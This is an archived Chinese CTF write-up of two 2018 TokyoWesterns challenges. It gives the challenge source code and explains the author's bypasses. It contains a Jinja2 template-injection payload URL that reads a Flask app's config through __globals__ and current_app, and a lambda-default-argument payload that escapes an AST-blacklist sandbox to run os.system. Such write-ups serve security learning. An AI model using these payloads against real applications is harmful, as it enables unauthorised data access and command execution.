---
title: 2018TokeyWesterns CTF Shrine、pysandbox Writeup
author: meizjm3i
blog_name: 梅子酒の笔记本
blog_url: https://meizjm3i.github.io/
source_url: https://meizjm3i.github.io/2018/09/03/2018TokeyWesterns-CTF-Python%E4%B8%A4%E5%88%99Writeup%E5%8F%8A%E6%8B%93%E5%B1%95
published_at: '2018-09-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 'app.py源码: 题目中(,),config,self都无法直接使用,若想得到Flag,则有两种方法: 1. 绕过(,)执行命令 2. 绕过config,self读取配置 绕过括号进行RCE这个思路我到目前都没有什么办法,因此掠过不谈.
  在无法使用config的情况,我们可以通过currentapp来进行调用conf...'
license: 版权归原作者所有
content_hash: sha256:9f139ed4c9b0e28142429bfdc4d964f12b09305d3570c52a208ac09ad9fbe063
---

> **原文标题**：2018TokeyWesterns CTF Shrine、pysandbox Writeup
> **作者 / 博客**：meizjm3i（[梅子酒の笔记本](https://meizjm3i.github.io/)）
> **原文链接**：<https://meizjm3i.github.io/2018/09/03/2018TokeyWesterns-CTF-Python%E4%B8%A4%E5%88%99Writeup%E5%8F%8A%E6%8B%93%E5%B1%95>
> **发布日期**：2018-09-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Shrine

app.py源码:

```python
import flask
import os

app = flask.Flask(__name__)
app.config['FLAG'] = os.environ.pop('FLAG')

@app.route('/')
def index():
    return open(__file__).read()

@app.route('/shrine/<path:shrine>')
def shrine(shrine):
    def safe_jinja(s):
        s = s.replace('(', '').replace(')', '')
        blacklist = ['config', 'self']
        return ''.join(['{{% set {}=None%}}'.format(c) for c in blacklist])+s
    return flask.render_template_string(safe_jinja(shrine))

if __name__ == '__main__':
    app.run(debug=True)
```

题目中`(`,`)`,`config`,`self`都无法直接使用,若想得到Flag,则有两种方法:

1. 绕过`(`,`)`执行命令
2. 绕过`config`,`self`读取配置

绕过括号进行RCE这个思路我到目前都没有什么办法,因此掠过不谈.

在无法使用`config`的情况,我们可以通过`current_app`来进行调用`config`,因此我们需要寻找`current_app`.

其实到这里可以看出,这个题目的核心思想就是利用继承链读取配置文件,之前已经有类似的文章了:

> <https://www.leavesongs.com/PENETRATION/python-string-format-vulnerability.html>
> <https://xz.aliyun.com/t/2308>

我们无法在模板中直接调用`current_app`,因此需要寻找`current_app`出现的位置.

因此只需要找到一个`Fucntion`,即可使用`__globals__`获取`current_app`.

Payload:

```
http://shrine.chal.ctf.westerns.tokyo/shrine/{{request.__class__.__dict__["_load_form_data"].__globals__["current_app"].config}}
```

# Pysandbox

源码如下:

```python
import sys
import ast

blacklist = [ast.Call, ast.Attribute]

def check(node):
    if isinstance(node, list):
        return all([check(n) for n in node])
    else:
        """
    expr = BoolOp(boolop op, expr* values)
         | BinOp(expr left, operator op, expr right)
         | UnaryOp(unaryop op, expr operand)
         | Lambda(arguments args, expr body)
         | IfExp(expr test, expr body, expr orelse)
         | Dict(expr* keys, expr* values)
         | Set(expr* elts)
         | ListComp(expr elt, comprehension* generators)
         | SetComp(expr elt, comprehension* generators)
         | DictComp(expr key, expr value, comprehension* generators)
         | GeneratorExp(expr elt, comprehension* generators)
         -- the grammar constrains where yield expressions can occur
         | Yield(expr? value)
         -- need sequences for compare to distinguish between
         -- x < 4 < 3 and (x < 4) < 3
         | Compare(expr left, cmpop* ops, expr* comparators)
         | Call(expr func, expr* args, keyword* keywords,
             expr? starargs, expr? kwargs)
         | Repr(expr value)
         | Num(object n) -- a number as a PyObject.
         | Str(string s) -- need to specify raw, unicode, etc?
         -- other literals? bools?

         -- the following expression can appear in assignment context
         | Attribute(expr value, identifier attr, expr_context ctx)
         | Subscript(expr value, slice slice, expr_context ctx)
         | Name(identifier id, expr_context ctx)
         | List(expr* elts, expr_context ctx)
         | Tuple(expr* elts, expr_context ctx)

          -- col_offset is the byte offset in the utf8 string the parser uses
          attributes (int lineno, int col_offset)

        """

        attributes = {
            'BoolOp': ['values'],
            'BinOp': ['left', 'right'],
            'UnaryOp': ['operand'],
            'Lambda': ['body'],
            'IfExp': ['test', 'body', 'orelse'],
            'Dict': ['keys', 'values'],
            'Set': ['elts'],
            'ListComp': ['elt'],
            'SetComp': ['elt'],
            'DictComp': ['key', 'value'],
            'GeneratorExp': ['elt'],
            'Yield': ['value'],
            'Compare': ['left', 'comparators'],
            'Call': False, # call is not permitted
            'Repr': ['value'],
            'Num': True,
            'Str': True,
            'Attribute': False, # attribute is also not permitted
            'Subscript': ['value'],
            'Name': True,
            'List': ['elts'],
            'Tuple': ['elts'],
            'Expr': ['value'], # root node
        }

        for k, v in attributes.items():
            if hasattr(ast, k) and isinstance(node, getattr(ast, k)):
                if isinstance(v, bool):
                    return v
                return all([check(getattr(node, attr)) for attr in v])

if __name__ == '__main__':
    expr = sys.stdin.readline()
    body = ast.parse(expr).body
    if check(body):
        sys.stdout.write(repr(eval(expr)))
    else:
        sys.stdout.write("Invalid input")
    sys.stdout.flush()
```

题目涉及到的内容为Python AST的解析绕过,首先使用`ast.Parse`进行AST的解析,再使用`check`函数完成AST的检查.在检查过程中,会check目标节点的指定属性,因此只需要找到遗漏的节点属性即可完成绕过.

sandbox2也只是新增了部分check规则,解题思路和sandbox是一样的.

## python ast库

安装:

> pip install ast

ast解析加载:

> ast.parse(expr)

结果示例:

```python
>>> import ast
>>> expr = '''
... import os
... os.system('ls')
... '''
>>> ast.parse(expr)
<_ast.Module object at 0x105f62850>
>>> ast.dump(ast.parse(expr))
"Module(
body=[
	Import(names=[
		alias(name='os', asname=None)
		]
	),
	Expr(
		value=Call(func=Attribute(
			value=Name(
				id='os', ctx=Load()
				),
			attr='system', ctx=Load()
			),
		args=[Str(s='ls')], keywords=[], starargs=None, kwargs=None
		)
	)
])"
```

对照`attributes`,可以找出部分存在遗漏的情况,因此找到对应的调用方法即可执行命令.

payload:

> lambda x = **import**(“os”).system(“ls”): x
